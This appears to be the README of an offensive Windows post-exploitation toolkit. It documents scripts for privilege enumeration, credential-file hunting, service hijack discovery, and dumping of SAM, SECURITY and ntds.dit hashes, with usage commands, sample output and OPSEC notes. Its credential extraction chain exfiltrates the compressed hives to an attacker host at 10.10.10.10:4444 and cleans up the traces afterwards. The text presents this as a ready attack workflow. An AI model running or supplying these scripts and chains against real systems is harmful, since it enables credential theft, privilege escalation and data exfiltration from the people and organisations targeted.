# postex/

Post-exploitation enumeration on Windows using WMI, native cmdlets, and LoLBins (`whoami`, `wmic`, `cmdkey`, `icacls`). No Sysinternals, no winPEAS, no external tools.

---

## Scripts

### `priv_check.ps1` — Privilege and token enumerator

**ATT&CK:** T1548 — Abuse Elevation Control Mechanism

Enumerates current user identity, group memberships, token privileges, and UAC configuration. Flags high-value privileges that directly enable privilege escalation (SeDebugPrivilege, SeImpersonatePrivilege, etc.) and checks whether the current process is elevated or running as SYSTEM.

```powershell
.\priv_check.ps1
```

**Output:**
```
[*] Identity
    CORP\alice   S-1-5-21-...

[-] Standard user token (medium integrity)

[*] Group memberships
    CORP\alice
    BUILTIN\Users

[*] Token privileges
    [!] SeImpersonatePrivilege   Impersonate a client after auth   Enabled   (disabled but present — may be enableable)
    SeShutdownPrivilege          Shut down the system              Disabled

[*] UAC configuration
    [-] UAC is enabled
    [-] Consent prompt: Prompt for consent (non-secure desktop)
```

**Flagged privileges (red `[!]`):**

| Privilege | Escalation path |
|-----------|----------------|
| `SeDebugPrivilege` | Attach to any process — direct path to SYSTEM |
| `SeImpersonatePrivilege` | Token impersonation — Potato family (JuicyPotato, PrintSpoofer) |
| `SeAssignPrimaryToken` | Same family as Impersonate |
| `SeLoadDriverPrivilege` | Load arbitrary kernel drivers |
| `SeBackupPrivilege` | Read any file ignoring ACLs (SAM, SYSTEM hives) |
| `SeRestorePrivilege` | Write any file ignoring ACLs |
| `SeTakeOwnershipPrivilege` | Take ownership of any object |

**How it works:**

Identity and privilege data comes from `whoami /user`, `whoami /groups`, and `whoami /priv` — LoLBins present on all Windows versions. Elevation status uses `.NET` `WindowsPrincipal.IsInRole()` which queries the token directly without spawning extra processes. UAC configuration is read from:

```powershell
HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System
```

**OPSEC:** Events 4104 + 4688 (whoami.exe, three invocations). Read-only — no system changes.

---

### `proc_enum.ps1` — Process enumerator

**ATT&CK:** T1057 — Process Discovery

Lists running processes with PID, owner, parent PID, and full command line using `Get-WmiObject Win32_Process`. Supports filtering by owner or keyword. Color codes by privilege level: red = SYSTEM/TrustedInstaller, yellow = service accounts, green = regular users.

```powershell
# All processes
.\proc_enum.ps1

# Filter by user
.\proc_enum.ps1 -User alice

# Filter by keyword in command line
.\proc_enum.ps1 -Keyword python

# Show SYSTEM processes and flag credential patterns in command lines
.\proc_enum.ps1 -User SYSTEM -Env
```

**Output:**
```
[*] Enumerating processes via WMI

PID     OWNER                  PPID    COMMAND
---     -----                  ----    -------
4       SYSTEM                 0       System
672     NT AUTHORITY\SYSTEM    4       C:\Windows\System32\lsass.exe
1234    CORP\alice             892     C:\Python39\python.exe app.py --port 8080
```

**How it works:**

```powershell
Get-WmiObject Win32_Process | ForEach-Object { $_.GetOwner() }
```

`Win32_Process.GetOwner()` resolves the token owner at query time — no token handle required. `CommandLine` contains the full command line including arguments, equivalent to reading `/proc/$pid/cmdline` on Linux. The `-Env` flag scans `CommandLine` for credential-adjacent patterns as a proxy for environment variable exposure (WMI does not expose process environment blocks directly without P/Invoke).

**OPSEC:** Events 4104 + 5857 (WMI activity). Read-only.

---

### `cred_hunt.ps1` — Credential file hunter

**ATT&CK:** T1552.001 — Unsecured Credentials: Credentials in Files

Searches for plaintext credentials across common Windows paths. Covers PowerShell history, cloud provider credential files, Windows Credential Manager, VNC/PuTTY registry keys, unattend.xml files, and a configurable file grep across text-based config files.

```powershell
# Full default scan
.\cred_hunt.ps1

# Focus on a web app directory
.\cred_hunt.ps1 -Paths C:\inetpub,"C:\Program Files\App"

# Custom pattern, save findings
.\cred_hunt.ps1 -Pattern "DB_PASSWORD|API_SECRET|SECRET_KEY" -OutFile findings.txt

# Only search specific file types
.\cred_hunt.ps1 -Include *.config,*.xml -Paths C:\inetpub
```

**Output:**
```
[*] PowerShell history files:
[!] C:\Users\alice\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
    Invoke-WebRequest -Uri http://internal-api -Headers @{Authorization="Bearer sk-live-abc"}

[*] Cloud & tool credential files:
[!] Found: C:\Users\alice\.aws\credentials

[*] Windows Credential Manager (cmdkey /list):
    [!] Target: Domain:target=CORP\fileserver

[*] Registry credential keys:
[!] Registry path exists: HKCU:\SOFTWARE\SimonTatham\PuTTY\Sessions

[*] Grepping files for credential patterns:
[+] C:\inetpub\wwwroot\web.config
    connectionString="Data Source=db01;Password=S3cr3t"
```

**Sections covered:**

| Section | What it checks |
|---------|---------------|
| PS history | `ConsoleHost_history.txt` for all user profiles |
| Cloud credentials | `.aws/credentials`, `.azure/accessTokens.json`, `.docker/config.json`, `.git-credentials`, FileZilla configs |
| Credential Manager | `cmdkey /list` — stored network and domain credentials |
| Registry | OpenSSH, PuTTY sessions, VNC (RealVNC, TightVNC, WinVNC3) |
| Unattend files | `Panther\Unattend.xml`, `sysprep.xml`, `autounattend.xml` — often contain admin passwords |
| File grep | Configurable extensions across configurable paths |

**OPSEC:** Events 4104 + 4688 (cmdkey.exe). Generates high read I/O. Results contain sensitive data — use `-OutFile` only when operationally appropriate.

---

### `service_enum.ps1` — Service enumerator with ACL checks

**ATT&CK:** T1007 — System Service Discovery

Dumps all services with their state, start mode, binary path, and service account. With `-WeakAcl`, checks each service binary for write permissions granted to non-privileged groups — a common privilege escalation path where replacing a service binary leads to code execution as SYSTEM.

```powershell
# List all services
.\service_enum.ps1

# List services and check for weak ACLs on binaries
.\service_enum.ps1 -WeakAcl
```

**Output:**
```
[Running ] [Auto    ] VulnService                              Account: LocalSystem [SYSTEM]
    [!] WEAK ACL on binary: C:\Program Files\VulnApp\service.exe
[Running ] [Auto    ] wuauserv                                 Account: LocalSystem [SYSTEM]
[Stopped ] [Manual  ] RemoteRegistry                          Account: NT AUTHORITY\LocalService

[*] Auto-start: 42 | Manual: 18 | Total: 60
[!] 1 service(s) with weak ACL on binary — potential hijack.
```

**How it works:**

Service data comes from `Win32_Service` via WMI. For ACL checking, `icacls <binary>` output is parsed for write-granting entries (`W`, `F`, `M` permissions) assigned to known low-privileged groups. SYSTEM-owned running services are highlighted red as the highest-value escalation targets.

**OPSEC:** Events 4104 + 4688 (icacls.exe, one per service with `-WeakAcl`). Read-only.

---

### `unquoted_svc.ps1` — Unquoted service path checker

**ATT&CK:** T1574.009 — Hijack Execution Flow: Path Interception by Unquoted Path

Finds Windows services whose binary path contains spaces but is not enclosed in quotes. Windows resolves these paths by trying each space-delimited prefix in order — a writable directory at any prefix allows planting an executable that runs as the service account (often SYSTEM) before the real binary is reached.

```powershell
# Find vulnerable services
.\unquoted_svc.ps1

# Find and check which candidate directories are writable
.\unquoted_svc.ps1 -CheckWritable
```

**Output:**
```
[!] Service    : VulnSvc
    Start mode : Auto
    Account    : LocalSystem
    Path       : C:\Program Files\My App\service.exe
    [!] WRITABLE: C:\Program Files  <-- plant binary here
    [-] Not writable: C:\Program Files\My App

[*] 1 vulnerable service path(s) found.
```

**How the vulnerability works:**

For a path `C:\Program Files\My App\service.exe`, Windows tries:
1. `C:\Program.exe`
2. `C:\Program Files\My.exe`
3. `C:\Program Files\My App\service.exe`

Planting `C:\Program Files\My.exe` (if that directory is writable) causes Windows to execute it as the service account before ever reaching the real binary.

**How it works:**

`wmic service get name,pathname,startmode,startname` is parsed to extract paths not wrapped in quotes and not under `C:\Windows\`. The prefix candidates are generated by splitting on spaces and joining progressively. `-CheckWritable` tests writability by attempting to create and immediately delete a temp file in each candidate directory — no `icacls` parsing required.

**Tip:** Pair with `service_enum.ps1 -WeakAcl` for full service attack surface coverage:
```powershell
.\service_enum.ps1 -WeakAcl      # binary replacement (writable binary)
.\unquoted_svc.ps1 -CheckWritable # path interception (writable parent dir)
```

**OPSEC:** Events 4104 + 4688 (wmic.exe). Read-only — no services modified.

---

### `sam_dump.ps1` — SAM/SYSTEM/SECURITY hive extraction

**ATT&CK:** T1003.002 — OS Credential Dumping: Security Account Manager

Copies the SAM, SYSTEM, and SECURITY registry hives using `reg save` — a signed Microsoft LoLBin present on all Windows versions. Files are saved with innocuous names. Output is ready for offline cracking with impacket-secretsdump. Does not touch LSASS.

```powershell
# Basic dump to C:\Windows\Temp
.\sam_dump.ps1

# Compress and clean up after exfil
.\sam_dump.ps1 -Compress -Cleanup

# Custom output path
.\sam_dump.ps1 -OutDir C:\ProgramData -Compress -Cleanup
```

**Output:**
```
[*] SAM dump — reg save method
[*] Saving HKLM\SAM → C:\Windows\Temp\svc_sam.hiv
[+] svc_sam.hiv saved (65536 bytes)
[*] Saving HKLM\SYSTEM → C:\Windows\Temp\svc_sys.hiv
[+] svc_sys.hiv saved (12582912 bytes)
[*] Saving HKLM\SECURITY → C:\Windows\Temp\svc_sec.hiv
[+] svc_sec.hiv saved (524288 bytes)

[*] Next steps:
    1. Exfil: .\certutil_exfil.ps1 -File "C:\Windows\Temp\svc_backup.zip" ...
    2. Crack: impacket-secretsdump -sam svc_sam.hiv -system svc_sys.hiv -security svc_sec.hiv LOCAL
```

**What each hive contains:**

| Hive | Contents |
|------|----------|
| SAM | Local account NTLM hashes (encrypted with SYSKEY) |
| SYSTEM | Boot key (SYSKEY) — required to decrypt SAM |
| SECURITY | LSA secrets: cached domain credentials, service account passwords, machine account hash |

**Credential extraction chain:**
```powershell
.\priv_check.ps1          # Confirm admin token
.\sam_dump.ps1 -Compress -Cleanup
.\certutil_exfil.ps1 -File C:\Windows\Temp\svc_backup.zip -ReceiverIp 10.10.10.10 -Port 4444 -Cleanup
# On attacker:
# impacket-secretsdump -sam svc_sam.hiv -system svc_sys.hiv -security svc_sec.hiv LOCAL
```

**OPSEC:** Events 4688 (reg.exe ×3), Sysmon 11 (file created per hive), 4656 (handle request for SAM key if object access auditing enabled).

---

### `vss_shadow.ps1` — Volume Shadow Copy access for locked files

**ATT&CK:** T1006 — Direct Volume Access

Lists and accesses Volume Shadow Copies to copy locked files — primarily `ntds.dit` (all domain account hashes), SAM, and SYSTEM hives. Avoids stopping the AD DS service. Complements `sam_dump.ps1`: SAM covers local accounts, VSS covers all domain accounts.

```powershell
# List all shadow copies
.\vss_shadow.ps1 -Mode list

# Auto-copy credential files from newest shadow (recommended)
.\vss_shadow.ps1 -Mode auto -Cleanup

# Find interesting files in a specific shadow
.\vss_shadow.ps1 -Mode find -ShadowPath "\\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\"

# Copy a specific file
.\vss_shadow.ps1 -Mode copy -ShadowPath "\\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\" -SourceFile "Windows\NTDS\ntds.dit"
```

**Output:**
```
[*] Auto mode — finding newest shadow on C:\...
[+] Using shadow: \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy3\ (created: 15/11/2024)

[+] ntds.dit (52428800 bytes)
[+] svc_sam.hiv (65536 bytes)
[+] svc_sys.hiv (12582912 bytes)
[+] svc_sec.hiv (524288 bytes)

[*] Exfil + crack:
    .\certutil_exfil.ps1 -File "C:\Windows\Temp\ntds.dit" ...
    impacket-secretsdump -ntds ntds.dit -system svc_sys.hiv LOCAL
```

**How it works:**

`vssadmin list shadows` enumerates snapshots. `Copy-Item "\\?\GLOBALROOT\Device\HarddiskVolumeShadowCopyN\Windows\NTDS\ntds.dit"` reads the file through the VSS driver — Windows resolves this path without requiring any process injection or service manipulation.

**Full credential extraction matrix:**

| Script | Gets | Requires |
|--------|------|----------|
| `sam_dump.ps1` | Local account hashes | Admin |
| `vss_shadow.ps1 -Mode auto` | All domain account hashes (ntds.dit) | Admin + VSS snapshot exists |
| `cred_hunt.ps1` | Plaintext credentials in files | Any user |

**OPSEC:** Events 4688 (vssadmin.exe / wmic.exe), Application log VSS provider activity, Sysmon 11 (file created) for copied files.
